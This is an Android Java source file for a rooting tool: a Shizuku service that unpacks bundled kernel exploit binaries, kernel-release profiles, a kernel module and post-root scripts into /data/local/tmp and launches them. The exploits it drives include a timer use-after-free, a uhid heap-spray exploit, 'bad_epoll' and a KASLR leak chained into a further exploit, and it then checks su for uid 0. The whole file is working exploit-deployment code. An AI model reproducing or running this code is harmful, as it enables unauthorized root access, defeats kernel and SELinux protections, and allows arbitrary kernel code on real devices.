package df.root;

import android.system.Os;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.lang.reflect.Method;
import java.util.Enumeration;
import java.util.concurrent.TimeUnit;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.zip.ZipEntry;
import java.util.zip.ZipFile;

/**
 * Runs in the process Shizuku starts as the shell user (uid 2000, u:r:shell:s0).
 * CVE-2026-98260 needs shell access to tracefs and /data/local/tmp, so the
 * exploit binary and its kernel profile are deployed and launched from here.
 */
public class UserService extends IUserService.Stub {
    private static final String BIN = "/data/local/tmp/dfroot-timer98260";
    private static final String CONF = "/data/local/tmp/dfroot-timer98260.conf";
    private static final String LOG = "/data/local/tmp/dfroot-timer98260.log";
    private static final String UHID_DIR = "/data/local/tmp/cve99491";
    private static final String BADEPOLL_DIR = "/data/local/tmp/badepoll";
    private static final String BADEPOLL_BIN_PATH = BADEPOLL_DIR + "/bad_epoll_nx789j";
    private static final String BADEPOLL_LOG = BADEPOLL_DIR + "/run.log";
    private static final String HIST_DIR = "/data/local/tmp/dfroot-hist99235";
    private static final String HIST_LOG = HIST_DIR + "/run.log";
    private static final int MAX_OUTPUT = 32 * 1024;

    public UserService() {
    }

    public UserService(android.content.Context context) {
    }

    @Override
    public void destroy() {
        System.exit(0);
    }

    @Override
    public void exit() {
        destroy();
    }

    @Override
    public String install(String apkPath) {
        try {
            cleanupOld();
            String release = shell("uname -r").trim();
            if (release.isEmpty()) {
                return "ERR cannot read kernel release";
            }
            File tmpBin = new File(BIN + ".new");
            File tmpConf = new File(CONF + ".new");
            String pickedConf = null;
            int binBytes = 0;
            try (ZipFile zf = new ZipFile(apkPath)) {
                ZipEntry binEntry = findEntry(zf, "assets/timer98260");
                if (binEntry == null) {
                    return "ERR assets/timer98260 not found in " + apkPath;
                }
                try (InputStream in = zf.getInputStream(binEntry)) {
                    byte[] data = readAll(in);
                    binBytes = data.length;
                    writeFile(tmpBin, data);
                }
                Enumeration<? extends ZipEntry> en = zf.entries();
                while (en.hasMoreElements()) {
                    ZipEntry e = en.nextElement();
                    String name = e.getName().replace('\\', '/');
                    if (!name.startsWith("assets/conf/") || !name.endsWith(".timer.conf")) {
                        continue;
                    }
                    byte[] data;
                    try (InputStream in = zf.getInputStream(e)) {
                        data = readAll(in);
                    }
                    String text = new String(data, "UTF-8");
                    Matcher m = Pattern.compile("(?m)^\\s*release\\s*=\\s*\"([^\"]+)\"")
                            .matcher(text);
                    if (m.find() && release.equals(m.group(1))) {
                        pickedConf = name;
                        writeFile(tmpConf, data);
                        break;
                    }
                }
            }
            if (pickedConf == null) {
                tmpBin.delete();
                tmpConf.delete();
                return "ERR no TimerUAF profile for release " + release;
            }
            if (!tmpBin.setExecutable(true, false)) {
                return "ERR chmod failed on " + tmpBin;
            }
            moveIntoPlace(tmpBin, BIN);
            moveIntoPlace(tmpConf, CONF);
            new File(LOG).delete();
            return "OK timer98260=" + binBytes + " bytes, release=" + release
                    + ", conf=" + pickedConf + ", uid=" + Os.getuid();
        } catch (Throwable t) {
            return "ERR install: " + t;
        }
    }

    @Override
    public String runDetached(String args) {
        try {
            if (!new File(BIN).canExecute() || !new File(CONF).isFile()) {
                return "ERR timer98260 or profile not deployed";
            }
            cleanupTemp();
            String cmd = "cd /data/local/tmp && /system/bin/setsid " + BIN
                    + " --conf " + CONF + " " + args
                    + " >" + LOG + " 2>&1 </dev/null &";
            Process p = new ProcessBuilder("/system/bin/sh", "-c", cmd)
                    .redirectErrorStream(true).start();
            p.waitFor(2, TimeUnit.SECONDS);
            Thread.sleep(500);
            return readLogTail();
        } catch (Throwable t) {
            return "ERR run: " + t;
        }
    }

    @Override
    public String readLogTail() {
        return readTail(LOG);
    }

    private static String readTail(String path) {
        try (FileInputStream in = new FileInputStream(path)) {
            long length = in.getChannel().size();
            long start = Math.max(0, length - MAX_OUTPUT);
            long skipped = 0;
            while (skipped < start) {
                long n = in.skip(start - skipped);
                if (n <= 0) break;
                skipped += n;
            }
            return new String(readAll(in), "UTF-8");
        } catch (Throwable t) {
            return "";
        }
    }

    @Override
    public String installUhid(String apkPath) {
        try {
            String release = shell("uname -r").trim();
            if (release.isEmpty()) return "ERR cannot read kernel release";
            File dir = new File(UHID_DIR);
            if (!dir.isDirectory() && !dir.mkdirs()) return "ERR mkdir failed: " + dir;
            new File(dir, "tool").delete();
            new File(dir, "tool.new").delete();
            new File(dir, "late-load.sh").delete();
            new File(dir, "profile.json").delete();
            new File(dir, "profile.json.new").delete();
            File tmpTool = new File(dir, "tool.new");
            File tmpConf = new File(dir, "profile.json.new");
            int toolBytes = 0;
            String picked = null;
            try (ZipFile zf = new ZipFile(apkPath)) {
                ZipEntry toolEntry = findEntry(zf, "assets/uhid99491/tool");
                ZipEntry scriptEntry = findEntry(zf, "assets/uhid99491/late-load.sh");
                if (toolEntry == null || scriptEntry == null) {
                    return "ERR assets/uhid99491 tool/script missing";
                }
                try (InputStream in = zf.getInputStream(toolEntry)) {
                    byte[] data = readAll(in);
                    toolBytes = data.length;
                    writeFile(tmpTool, data);
                }
                try (InputStream in = zf.getInputStream(scriptEntry)) {
                    writeFile(new File(dir, "late-load.sh"), readAll(in));
                }
                Enumeration<? extends ZipEntry> en = zf.entries();
                while (en.hasMoreElements()) {
                    ZipEntry e = en.nextElement();
                    String name = e.getName().replace('\\', '/');
                    if (!name.startsWith("assets/conf/") || !name.endsWith(".uhid.conf")) {
                        continue;
                    }
                    byte[] data;
                    try (InputStream in = zf.getInputStream(e)) {
                        data = readAll(in);
                    }
                    String text = new String(data, "UTF-8");
                    Matcher m = Pattern.compile("(?m)^\\s*\"release\"\\s*:\\s*\"([^\"]+)\"")
                            .matcher(text);
                    if (m.find() && release.equals(m.group(1))) {
                        picked = name;
                        writeFile(tmpConf, data);
                        break;
                    }
                }
            }
            if (picked == null) {
                tmpTool.delete();
                tmpConf.delete();
                return "ERR no UhidRoot profile for release " + release;
            }
            moveIntoPlace(tmpTool, new File(dir, "tool").getAbsolutePath());
            moveIntoPlace(tmpConf, new File(dir, "profile.json").getAbsolutePath());
            shell("chmod 755 " + UHID_DIR + "/late-load.sh");
            return "OK uhid99491=" + toolBytes + " bytes, release=" + release
                    + ", conf=" + picked + ", uid=" + Os.getuid();
        } catch (Throwable t) {
            return "ERR installUhid: " + t;
        }
    }

    @Override
    public String runUhid(String managerPackage) {
        try {
            if (managerPackage == null || !managerPackage.matches("[A-Za-z0-9._]+")) {
                return "ERR invalid manager package";
            }
            File dir = new File(UHID_DIR);
            if (!new File(dir, "tool").canExecute() || !new File(dir, "profile.json").isFile()
                    || !new File(dir, "late-load.sh").isFile()) {
                return "ERR UhidRoot files not deployed";
            }
            new File(dir, "late-load.txt").delete();
            new File(dir, "late-load.txt.manager-started").delete();
            new File(dir, "reclaim-calib").delete();
            String cmd = "cd " + UHID_DIR
                    + " && CVE99491_SPRAY_UDP=1 CVE99491_KEEP_PERMISSIVE=1 MGR_PKG='"
                    + managerPackage + "' CVE99491_RUNMETA='ver=dfroot prof=uhid'"
                    + " CVE99491_SHELL_CMD='OUT=" + UHID_DIR + "/late-load.txt sh "
                    + UHID_DIR + "/late-load.sh'"
                    + " timeout 110 ./tool --mode=real_cred --force-fire"
                    + " --spray 4096 --spread 4096 300 --profile ./profile.json"
                    + " --workdir " + UHID_DIR
                    + "; rc=$?; echo TOOL_RC=$rc; echo ---late-load;"
                    + " tail -60 " + UHID_DIR + "/late-load.txt 2>&1; exit $rc";
            Process p = new ProcessBuilder("/system/bin/sh", "-c", cmd)
                    .redirectErrorStream(true).start();
            String out = new String(readAll(p.getInputStream()), "UTF-8");
            p.waitFor(120, TimeUnit.SECONDS);
            return out;
        } catch (Throwable t) {
            return "ERR runUhid: " + t;
        }
    }

    @Override
    public String installBadEpoll(String apkPath) {
        try {
            File dir = new File(BADEPOLL_DIR);
            if (!dir.isDirectory() && !dir.mkdirs()) {
                return "ERR mkdir failed: " + dir;
            }
            File tmpBin = new File(BADEPOLL_BIN_PATH + ".new");
            File tmpKo = new File(BADEPOLL_DIR + "/dfroot-uar.ko.new");
            File tmpScript = new File(BADEPOLL_DIR + "/postroot.sh.new");
            tmpBin.delete();
            tmpKo.delete();
            tmpScript.delete();
            int binBytes = 0, koBytes = 0, scriptBytes = 0;
            try (ZipFile zf = new ZipFile(apkPath)) {
                ZipEntry binEntry = findEntry(zf, "lib/arm64-v8a/libbadepoll.so");
                ZipEntry koEntry = findEntry(zf, "assets/bad_epoll/dfroot-uar.ko");
                ZipEntry scriptEntry = findEntry(zf, "assets/bad_epoll/postroot.sh");
                if (binEntry == null || koEntry == null || scriptEntry == null) {
                    return "ERR bad_epoll entries missing in " + apkPath;
                }
                try (InputStream in = zf.getInputStream(binEntry)) {
                    byte[] data = readAll(in);
                    binBytes = data.length;
                    writeFile(tmpBin, data);
                }
                try (InputStream in = zf.getInputStream(koEntry)) {
                    byte[] data = readAll(in);
                    koBytes = data.length;
                    writeFile(tmpKo, data);
                }
                try (InputStream in = zf.getInputStream(scriptEntry)) {
                    byte[] data = readAll(in);
                    scriptBytes = data.length;
                    writeFile(tmpScript, data);
                }
            }
            moveIntoPlace(tmpBin, BADEPOLL_BIN_PATH);
            shell("chmod 755 " + BADEPOLL_BIN_PATH);
            moveIntoPlace(tmpKo, BADEPOLL_DIR + "/dfroot-uar.ko");
            shell("chmod 644 " + BADEPOLL_DIR + "/dfroot-uar.ko");
            moveIntoPlace(tmpScript, BADEPOLL_DIR + "/postroot.sh");
            shell("chmod 755 " + BADEPOLL_DIR + "/postroot.sh");
            new File(BADEPOLL_LOG).delete();
            new File(BADEPOLL_DIR + "/bad_epoll.stage").delete();
            return "OK badepoll=" + binBytes + " bytes, ko=" + koBytes
                    + ", script=" + scriptBytes + ", uid=" + Os.getuid();
        } catch (Throwable t) {
            return "ERR installBadEpoll: " + t;
        }
    }

    @Override
    public String runBadEpoll(String managerPackage) {
        try {
            if (managerPackage == null || !managerPackage.matches("[A-Za-z0-9._]+")) {
                return "ERR invalid manager package";
            }
            if (!new File(BADEPOLL_BIN_PATH).canExecute()
                    || !new File(BADEPOLL_DIR + "/dfroot-uar.ko").isFile()
                    || !new File(BADEPOLL_DIR + "/postroot.sh").isFile()) {
                return "ERR Bad Epoll files not deployed";
            }
            new File(BADEPOLL_LOG).delete();
            new File(BADEPOLL_DIR + "/bad_epoll.stage").delete();
            String cmd = "cd " + BADEPOLL_DIR
                    + " && KSU_PACKAGE='" + managerPackage + "'"
                    + " /system/bin/setsid " + BADEPOLL_BIN_PATH
                    + " --root --cc-max=8 --cmd " + BADEPOLL_DIR + "/postroot.sh"
                    + " --stage-log=" + BADEPOLL_DIR + "/bad_epoll.stage"
                    + " >" + BADEPOLL_LOG + " 2>&1 </dev/null &";
            Process p = new ProcessBuilder("/system/bin/sh", "-c", cmd)
                    .redirectErrorStream(true).start();
            p.waitFor(2, TimeUnit.SECONDS);
            Thread.sleep(500);
            return readBadEpollLogTail();
        } catch (Throwable t) {
            return "ERR runBadEpoll: " + t;
        }
    }

    @Override
    public String readBadEpollLogTail() {
        return readTail(BADEPOLL_LOG);
    }

    @Override
    public String installHist(String apkPath) {
        try {
            String release = shell("uname -r").trim();
            if (release.isEmpty()) return "ERR cannot read kernel release";
            File dir = new File(HIST_DIR);
            if (!dir.isDirectory() && !dir.mkdirs()) {
                return "ERR mkdir failed: " + dir;
            }
            File tmpBin = new File(HIST_DIR + "/cve99235.new");
            File tmpLeak = new File(HIST_DIR + "/bad_epoll_leak.new");
            File tmpKo = new File(HIST_DIR + "/dfroot-uar.ko.new");
            File tmpProfile = new File(HIST_DIR + "/profile.new");
            tmpBin.delete();
            tmpLeak.delete();
            tmpKo.delete();
            tmpProfile.delete();
            int binBytes = 0, leakBytes = 0, koBytes = 0;
            String picked = null;
            try (ZipFile zf = new ZipFile(apkPath)) {
                ZipEntry binEntry = findEntry(zf, "lib/arm64-v8a/libhist99235.so");
                ZipEntry leakEntry = findEntry(zf, "lib/arm64-v8a/libbadepoll.so");
                ZipEntry koEntry = findEntry(zf, "assets/bad_epoll/dfroot-uar.ko");
                if (binEntry == null || leakEntry == null || koEntry == null) {
                    return "ERR hist99235 entries missing in " + apkPath;
                }
                try (InputStream in = zf.getInputStream(binEntry)) {
                    byte[] data = readAll(in);
                    binBytes = data.length;
                    writeFile(tmpBin, data);
                }
                try (InputStream in = zf.getInputStream(leakEntry)) {
                    byte[] data = readAll(in);
                    leakBytes = data.length;
                    writeFile(tmpLeak, data);
                }
                try (InputStream in = zf.getInputStream(koEntry)) {
                    byte[] data = readAll(in);
                    koBytes = data.length;
                    writeFile(tmpKo, data);
                }
                Enumeration<? extends ZipEntry> en = zf.entries();
                while (en.hasMoreElements()) {
                    ZipEntry e = en.nextElement();
                    String name = e.getName().replace('\\', '/');
                    if (!name.startsWith("assets/conf/") || !name.endsWith(".hist.conf")) {
                        continue;
                    }
                    byte[] data;
                    try (InputStream in = zf.getInputStream(e)) {
                        data = readAll(in);
                    }
                    String text = new String(data, "UTF-8");
                    Matcher m = Pattern.compile("(?m)^\\s*release\\s*=\\s*([^\\r\\n]+)")
                            .matcher(text);
                    if (m.find() && release.equals(m.group(1).trim())) {
                        picked = name;
                        writeFile(tmpProfile, data);
                        break;
                    }
                }
            }
            if (picked == null) {
                tmpBin.delete();
                tmpLeak.delete();
                tmpKo.delete();
                tmpProfile.delete();
                return "ERR no Hist99235 profile for release " + release;
            }
            moveIntoPlace(tmpBin, HIST_DIR + "/cve99235");
            moveIntoPlace(tmpLeak, HIST_DIR + "/bad_epoll_leak");
            moveIntoPlace(tmpKo, HIST_DIR + "/dfroot-uar.ko");
            moveIntoPlace(tmpProfile, HIST_DIR + "/profile");
            shell("chmod 644 " + HIST_DIR + "/dfroot-uar.ko " + HIST_DIR + "/profile");
            String script = "#!/system/bin/sh\n"
                    + "cd /data/local/tmp/dfroot-hist99235 || exit 1\n"
                    + "LEAK=\"$(./bad_epoll_leak --kaslr-leak-only 2>&1)\"\n"
                    + "echo \"$LEAK\"\n"
                    + "SLIDE=\"$(printf '%s\\n' \"$LEAK\" | sed -n 's/.*slide=\\([0-9a-fA-F]*\\).*/\\1/p' | tail -1)\"\n"
                    + "if [ -z \"$SLIDE\" ]; then echo \"ERR kaslr leak parse failed\"; exit 1; fi\n"
                    + "echo \"SLIDE=0x$SLIDE\"\n"
                    + "CVE99235_PROFILE=/data/local/tmp/dfroot-hist99235/profile CVE99235_KO=/data/local/tmp/dfroot-hist99235/dfroot-uar.ko ./cve99235 \"0x$SLIDE\"\n"
                    + "RC=$?\n"
                    + "echo \"HIST_RC=$RC\"\n";
            File run = new File(HIST_DIR, "run.sh");
            writeFile(run, script.getBytes("UTF-8"));
            run.setExecutable(true, false);
            new File(HIST_LOG).delete();
            return "OK hist99235=" + binBytes + " bytes, leak=" + leakBytes
                    + ", ko=" + koBytes + ", release=" + release
                    + ", profile=" + picked + ", uid=" + Os.getuid();
        } catch (Throwable t) {
            return "ERR installHist: " + t;
        }
    }

    @Override
    public String runHist() {
        try {
            if (!new File(HIST_DIR + "/cve99235").canExecute()
                    || !new File(HIST_DIR + "/bad_epoll_leak").canExecute()
                    || !new File(HIST_DIR + "/profile").isFile()
                    || !new File(HIST_DIR + "/dfroot-uar.ko").isFile()
                    || !new File(HIST_DIR + "/run.sh").isFile()) {
                return "ERR Hist99235 files not deployed";
            }
            new File(HIST_LOG).delete();
            String cmd = "cd " + HIST_DIR + " && /system/bin/setsid /system/bin/sh "
                    + HIST_DIR + "/run.sh >" + HIST_LOG + " 2>&1 </dev/null &";
            Process p = new ProcessBuilder("/system/bin/sh", "-c", cmd)
                    .redirectErrorStream(true).start();
            p.waitFor(2, TimeUnit.SECONDS);
            Thread.sleep(500);
            return readHistLogTail();
        } catch (Throwable t) {
            return "ERR runHist: " + t;
        }
    }

    @Override
    public String readHistLogTail() {
        return readTail(HIST_LOG);
    }

    @Override
    public String suCheck() {
        String out = shell("timeout 4 su -c id 2>&1").trim();
        if (out.contains("uid=0")) return out;
        String fallback = shell("timeout 4 /data/adb/ksu/bin/su -c id 2>&1").trim();
        return fallback.isEmpty() ? out : fallback;
    }

    private static ZipEntry findEntry(ZipFile zf, String wanted) {
        Enumeration<? extends ZipEntry> en = zf.entries();
        while (en.hasMoreElements()) {
            ZipEntry e = en.nextElement();
            if (e.getName().replace('\\', '/').equals(wanted)) return e;
        }
        return null;
    }

    private static void writeFile(File f, byte[] data) throws IOException {
        try (FileOutputStream out = new FileOutputStream(f)) {
            out.write(data);
        }
    }

    private static void moveIntoPlace(File src, String dest) throws Exception {
        Process p = new ProcessBuilder("/system/bin/sh", "-c",
                "chmod 755 " + src.getAbsolutePath() + " && mv -f "
                        + src.getAbsolutePath() + " " + dest).start();
        if (!p.waitFor(5, TimeUnit.SECONDS) || p.exitValue() != 0) {
            throw new IOException("mv failed for " + dest);
        }
    }

    private static void cleanupOld() {
        new File(BIN).delete();
        new File(BIN + ".new").delete();
        new File(CONF).delete();
        new File(CONF + ".new").delete();
        new File(LOG).delete();
    }

    private static void cleanupTemp() {
        new File(BIN + ".new").delete();
        new File(CONF + ".new").delete();
    }

    private String shell(String cmd) {
        try {
            Process p = new ProcessBuilder("/system/bin/sh", "-c", cmd)
                    .redirectErrorStream(true).start();
            String text = new String(readAll(p.getInputStream()), "UTF-8");
            p.waitFor(5, TimeUnit.SECONDS);
            return text;
        } catch (Throwable t) {
            return "";
        }
    }

    private static byte[] readAll(InputStream in) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        for (int n; (n = in.read(buf)) > 0; ) out.write(buf, 0, n);
        return out.toByteArray();
    }
}
